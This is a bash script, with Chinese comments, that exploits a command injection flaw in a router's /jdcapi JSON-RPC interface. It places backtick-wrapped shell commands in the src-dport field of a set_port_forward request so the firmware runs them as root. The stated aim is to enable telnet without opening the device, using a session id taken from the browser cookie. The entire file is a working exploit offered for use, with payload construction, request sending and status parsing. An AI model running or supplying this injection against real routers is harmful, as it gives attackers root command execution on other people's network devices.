#!/usr/bin/env bash
# 02-inject.sh — set_port_forward 命令注入执行器(免拆开telnet的核心)
# 用法: SESSIONID=<后台sessionid> 02-inject.sh "cmd1" ["cmd2" ...]
# 限制: cmd 不能含分号/>>/管道(会被固件前置校验拒掉,返回status:4)
# 原理: /jdcapi JSON-RPC,src-dport 字段 "1234;\`命令\`" 触发root shell执行
# 依赖: python3（优先）或 jq，用于 JSON 编码和响应解析
set -u -o pipefail
ROUTER_IP=${ROUTER_IP:-192.168.68.1}
S=${SESSIONID:?缺少SESSIONID(登录路由器后台后,F12输入document.cookie获取)}
[ $# -lt 1 ] && { echo "usage: SESSIONID=xxx $0 cmd..."; exit 2; }

json_quote() {
  if command -v python3 >/dev/null 2>&1; then
    JSON_VALUE=$1 python3 -c 'import json, os; print(json.dumps(os.environ["JSON_VALUE"], ensure_ascii=False), end="")'
  elif command -v jq >/dev/null 2>&1; then
    jq -Rn --arg value "$1" '$value'
  else
    case "$1" in
      *'"'*|*'\'*|*$'\n'*|*$'\r'*|*$'\t'*)
        echo "❌ 缺少 python3/jq，且参数包含 JSON 需要转义的字符" >&2
        return 1
        ;;
      *) printf '"%s"' "$1" ;;
    esac
  fi
}

parse_status() {
  if command -v python3 >/dev/null 2>&1; then
    RESP=$1 python3 - <<'PY'
import json
import os

try:
    data = json.loads(os.environ["RESP"])
except Exception:
    print("invalid-json")
    raise SystemExit

if isinstance(data, dict) and data.get("error") is not None:
    message = json.dumps(data["error"], ensure_ascii=False)
    print("access-denied" if "Access denied" in message else "rpc-error")
    raise SystemExit

status = data.get("status") if isinstance(data, dict) else None
result = data.get("result") if isinstance(data, dict) else None
if isinstance(result, list):
    for item in reversed(result):
        if isinstance(item, dict) and "status" in item:
            status = item["status"]
            break
print(status if status is not None else "unknown")
PY
  elif command -v jq >/dev/null 2>&1; then
    printf '%s' "$1" | jq -r 'if .error then (if ((.error|tostring)|test("Access denied";"i")) then "access-denied" else "rpc-error" end) elif (.result | type) == "array" then ([.result[] | select(type == "object" and has("status")) | .status] | last // "unknown") elif has("status") then .status else "unknown" end' 2>/dev/null || printf 'invalid-json\n'
  else
    case "$1" in
      *'Access denied'*) printf 'access-denied\n' ;;
      *)
        if [[ "$1" =~ \"status\"[[:space:]]*:[[:space:]]*1([,}]|$) ]]; then
          printf '1\n'
        else
          printf 'unknown\n'
        fi
        ;;
    esac
  fi
}

for cmd in "$@"; do
  session_json=$(json_quote "$S") || exit 1
  inject_value=$(printf '%s%s%s' '1234;' '`' "$cmd" '`')
  inject_json=$(json_quote "$inject_value") || exit 1
  payload=$(printf '{"jsonrpc":"2.0","id":1,"method":"call","params":[%s,"jdcapi.static","set_port_forward",{"on-off":1,"name":"t1","proto":"TCP","src-dport":%s,"ipaddr":"192.168.1.100","dest-port":"80","edit":1}]}' "$session_json" "$inject_json")
  if ! resp=$(curl -fsS -m 10 -X POST "http://$ROUTER_IP/jdcapi" -H 'Content-Type: application/json' --data-binary "$payload"); then
    echo "[$cmd] ❌ HTTP 请求失败" >&2
    exit 1
  fi
  status=$(parse_status "$resp")
  case "$status" in
    1) echo "[$cmd] ✅ 已生效: $resp" ;;
    access-denied) echo "[$cmd] ❌ 会话无效,重新获取sessionid" >&2; exit 1 ;;
    rpc-error) echo "[$cmd] ❌ JSON-RPC 返回错误: $resp" >&2; exit 1 ;;
    invalid-json) echo "[$cmd] ❌ 响应不是合法 JSON: $resp" >&2; exit 1 ;;
    *) echo "[$cmd] ❌ 未生效或被拒绝: $resp" >&2; exit 1 ;;
  esac
  sleep 1.5
done
